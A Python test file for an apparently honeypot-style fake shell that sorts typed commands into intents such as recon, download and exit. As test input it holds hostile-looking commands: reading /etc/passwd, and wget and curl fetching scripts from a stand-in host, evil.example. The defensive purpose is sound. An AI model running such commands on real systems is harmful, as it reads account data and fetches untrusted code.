from services.fakeshell import ShellState, run_command


def test_recon_commands_report_intent():
    state = ShellState(username="root")
    out, intent = run_command("whoami", state)
    assert out.strip() == "root"
    assert intent == "recon"

    out, intent = run_command("uname -a", state)
    assert "Linux" in out
    assert intent == "recon"


def test_cat_passwd_returns_fake_file():
    state = ShellState()
    out, intent = run_command("cat /etc/passwd", state)
    assert "root:x:0:0" in out
    assert intent == "recon"


def test_download_tools_flag_download_intent():
    state = ShellState()
    _, intent = run_command("wget http://evil.example/x.sh", state)
    assert intent == "download"
    _, intent = run_command("curl http://evil.example/y", state)
    assert intent == "download"


def test_cd_updates_cwd():
    state = ShellState(username="root", cwd="/root")
    run_command("cd /tmp", state)
    assert state.cwd == "/tmp"


def test_exit_reports_exit_intent():
    _, intent = run_command("exit", ShellState())
    assert intent == "exit"


def test_unknown_command_is_not_found():
    out, intent = run_command("definitelynotacommand", ShellState())
    assert "command not found" in out
    assert intent == ""


def test_prompt_reflects_user():
    assert ShellState(username="root").prompt.endswith("# ")
    assert ShellState(username="alice", cwd="/home/alice").prompt.endswith("$ ")
